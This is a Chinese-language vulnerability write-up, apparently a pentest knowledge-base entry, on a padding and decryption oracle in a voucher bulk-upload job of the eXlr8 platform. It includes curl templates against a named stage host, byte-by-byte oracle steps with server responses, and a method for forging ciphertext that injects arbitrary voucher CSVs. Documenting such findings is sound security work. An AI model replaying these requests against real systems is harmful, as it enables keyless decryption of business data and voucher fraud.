# eXlr8 批量券作业（VOUCHER_BULK_UPLOAD）CBC 解密缺陷：iv:=ciphertext[:16] + padding 报错回显明文字节 = 免密钥解密/伪造 oracle

## 0. 一句话结论

批量券作业的解密实现有两个叠加缺陷：

1. **IV 取自密文本身**：`iv := ciphertext[:16]`，`body := ciphertext[16:]` —— IV 由验证者提交的字节直接决定；
2. **错误串回显明文字节值**：
   - `failed to decrypt voucher bulk upload data: invalid padding value: <V>` —— V = 解密结果的最后一个字节；
   - `failed to decrypt voucher bulk upload data: inconsistent padding at position <P>: expected <N>, got <G>` —— G = 解密结果 P 位置的字节。

因为 `P1 = D(C) XOR IV` 且 IV 完全受控，验证者在**完全不知道 AES 密钥**的前提下可以：

- 逐字节读出服务端的解密结果（约 1 次请求换 1 字节明文）；
- 构造出 padding 合法、内容任意的明文（自造券 CSV），使作业越过 decrypt 阶段进入 CSV 解析。

因此「真实批量券文件用了别的密钥」不再是障碍 —— 不需要解真实文件，自己造一封即可。

## 1. 与库内相邻条目的区别（先看，别重复）

- **kb#27371** `kstore-crm-jobs-voucher-bulk-upload-fileurl-serverfetch-hard`：同一个 jobType 的**服务端 S3 代读 + 前端硬编码 AES 常量**。本条不依赖 fileUrl 面、不依赖任何密钥，缺陷在解密器本身。
- **kb#27530** `kstore-voucher-bulk-upload-selfcrafted-source-chain-blocked`（negative）：当时判「自造券源不通」的两条理由是「上传桶 ≠ worker 授权桶（403 AccessDenied）」和「真实密文不受前端常量密钥控制」。第二条观测仍然为真，但**不再是阻碍**：本 oracle 绕过密钥需求。第一条（桶授权）与本条无关，仍按原结论判。
- 组合用法：只要能通过上传面把自造对象放进 worker 可读桶，或让 `fileUrl` 指向任一 worker 可达对象，本条就能把该对象「解密」成任意 CSV。

## 2. 前置条件

1. 一枚可调用 `/v1/jobs/enqueue` 与 `/v1/file-upload/upload` 的 Bearer（本例 stage `SUPER_ADMIN`，含 2FA TOTP，需每轮本地重签；JWT TTL 约 3600s）。
2. 请求头 `storeId: <store-slug>`（slug 形式；数字 id 会 404）。
3. **必须直连**：`curl --noproxy '*'`，或 python `http.client(verify=False)` / `requests(trust_env=False)`。本机 mitmproxy 会改写响应，是最常见的假阴性来源。
4. `jobType` 必须是 `VOUCHER_BULK_UPLOAD`；`fileUrl` 必须是带 scheme + host 的**绝对 URL**（裸 key 会被入队层 500 拒绝）。
5. 作业异步：`enqueue` 只返回 `jobId`，真实结果必须另发 `GET /v1/jobs/{jobId}` 读 `status` 与 `details.error`。

## 3. 请求模板

```bash
H=https://stage-platform-exlr8.exlr8now.com
TOK='<BEARER>'; SID='<store-slug>'
C=(-H "Authorization: Bearer $TOK" -H "storeId: $SID" -H 'Content-Type: application/json')

# ① 把自造密文投到 worker 可读桶（file 内容 = base64 的原始字节）
python3 -c "import base64;open('/tmp/z16.bin','wb').write(base64.b64encode(b'\x00'*16))"
curl -sS --noproxy '*' -X PUT "$H/v1/file-upload/upload" "${C[@]}" \
  -F 'objectName=bulkUploads/VOUCHER_BULK_UPLOAD/zz-probe16.csv' \
  -F 'accessibilityOfUpload=public' \
  -F 'file=@/tmp/z16.bin;type=text/csv'
# → 200 {"fileUrl":"https://<bucket>.s3.<region>.amazonaws.com/bulkUploads/.../zz-probe16.csv"}

# ② 入队
curl -sS --noproxy '*' -X POST "$H/v1/jobs/enqueue" "${C[@]}" \
  -d '{"fileUrl":"<① 的 fileUrl>","jobType":"VOUCHER_BULK_UPLOAD","uploadedBy":"<email>"}'
# → 200 {"jobId":"<uuid>","message":"Job successfully enqueued"}

# ③ 读作业结果（唯一判据来源）
curl -sS --noproxy '*' "$H/v1/jobs/<jobId>" \
  -H "Authorization: Bearer $TOK" -H "storeId: $SID"
```

## 4. 推导链与逐步判据

### A. 定字节边界：IV = 密文前 16 字节

密文 = `base64(全零 N 字节)`：

| N | `details.error` |
|---|---|
| 16 | `failed to decrypt voucher bulk upload data: decrypted plaintext is empty` |
| 32 | `...: invalid padding value: 143` |
| 48 | `...: invalid padding value: 143` |
| 64 | `...: invalid padding value: 143` |

判据：16B 报 `plaintext is empty`（解出 0 字节），32B 起才报 padding ⇒ 前 16 字节被当作 IV 消耗、不参与解密输出；密文体长度 = N-16。用「IV 为外部常量」无法解释 16B/32B 的差异。

### B. IV 差分：先写预测再验（线性关系）

固定密文体 `C = 0x11 * 16`，只改前 16 字节的**最后一字节** v，取 `0x00 / 0x01 / 0x10 / 0x20`：

| v | 回显 `invalid padding value:` | 预测（143 XOR v） |
|---|---|---|
| 0x00 | 143 | 143 |
| 0x01 | 142 | 142 |
| 0x10 | 159 | 159 |
| 0x20 | 175 | 175 |

判据：`P_last = 143 XOR v` 逐值线性 ⇒ CBC 成立（`P1 = D(C) XOR IV`），且 IV 完全由验证者提供的密文前缀控制，不是服务端常量。

### C. 读任意明文字节（oracle 强度高于经典 padding oracle）

1. prev 全零 → 得 `D(C)[15] = 146`（回显 146）。
2. 置 `prev[15] = 146 ^ 0x02`，使期望 padding 长度 n=2，此时报 `inconsistent padding at position 1: expected 2, got 224` ⇒ `D(C)[14] = 224`。

判据：错误串直接给出明文字节值，**约 1 次请求读 1 个字节**；不需要像经典 padding oracle 那样靠猜测。

### D. 解密「通过」的分叉（不是绕过校验，是根本无密钥）

构造 `prev[15] = 146 ^ 0x01 = 147`，使明文最后字节 = `0x01`（合法 padding）：

```json
{"status":"PROCESSING_FILE","details":{"error":""},"metrics":{"totalRows":0,"successfulRows":0,"failedRows":0,"fileSizeBytes":0}}
```

同批对照（全零 32B，padding=143 非法）仍为 `FAILED` + `invalid padding value: 143`。

判据：错误完全离开 decrypt 错误族、进入 CSV 解析阶段 ⇒ 服务端已把解出的字节当业务 CSV 处理，密钥域（前端常量 / KMS / store 分支密钥）不再是阻碍。

## 5. 影响

- 无需任何密钥即可**解密**平台批量券信封（首个块已实证，后续块同理：把已读出的块当作下一块的 prev 即可）；
- 可**伪造**任意通过解密与 padding 校验的 CSV 明文（券码 / 面值 / 收款主体等内容由验证者指定），直通内部发券管道；
- 泄露面是「解密后的业务明文」，不止格式信息。

## 6. 边界（据实，不超卖）

- 本轮逐字节解完 16 字节块后**被 worker 队列阻塞打断**：构造合法 padding 的 job 停在 `PROCESSING_FILE` 超过 3 分钟不终态，随后基线 job 也先返回 `PENDING`、后恢复 `FAILED`；`GET /v1/jobs?limit=8` 当时显示 6 FAILED + 1 PROCESSING_FILE + 1 PENDING。
- 因此「合法密文 CSV → COMPLETED → successfulRows>0 → 自造券落库 → 券包可查」这一段**本轮为零**，不要写成「已可发卡」。
- 全部证据来自 **stage**；prod 是否同样回显详细 padding 文案未验（若 prod 只回通用文案，影响面限 stage）。
- 未验证 MIME/后缀是否影响解析器分支；`text/csv` 只是当年样本用的类型。

## 7. 证伪条件（下次先跑这个，别直接推翻）

1. 固定密文体、只改 IV 第 16 字节以外的位置时 `P_last` 不随之变化 ⇒ 「IV=前 16 字节」归因推翻。
2. 另一环境下 16 字节密文也报 `invalid padding`（而非 `empty`）⇒ `iv:=ct[:16]` 只是单实现特征。
3. 构造合法 padding 后作业仍报 decrypt 类错误 ⇒ 「解密已通过」推翻（实测应为 `PROCESSING_FILE` + 空 error）。
4. 错误串只存在于 stage、prod 回通用文案 ⇒ 影响面限 stage。

## 8. 失败时的常见原因

1. **走了本机 mitmproxy** → 响应被改写或 000/SSL 错误。必须 `--noproxy '*'` / `trust_env=False`。
2. **只在本地算 IV，没把密文送去服务端解** → 本缺陷全部判据都来自服务端错误串，必须走 enqueue + job 详情。
3. **`fileUrl` 用了相对 key** → 入队 500 `Invalid request`；必须绝对 URL。
4. **`storeId` 用了数字 id** → 404；必须 slug。
5. **Bearer 过期 / TOTP 未重签** → 401，被误判为接口关闭。
6. **自定义密文长度不是 16 的整数倍** → base64 解码或块切分先失败，看不到 padding 判据；先对齐到 16 字节。
7. **enqueue 200 就下结论** → 那只代表受理，必须读 `GET /v1/jobs/{jobId}` 的 `details.error`。
8. **把 `PROCESSING_FILE` 当失败** → 这恰恰是「解密已通过」的阳性判据；但也要注意队列可能长时间不终态，别把阻塞误判为漏洞不存在。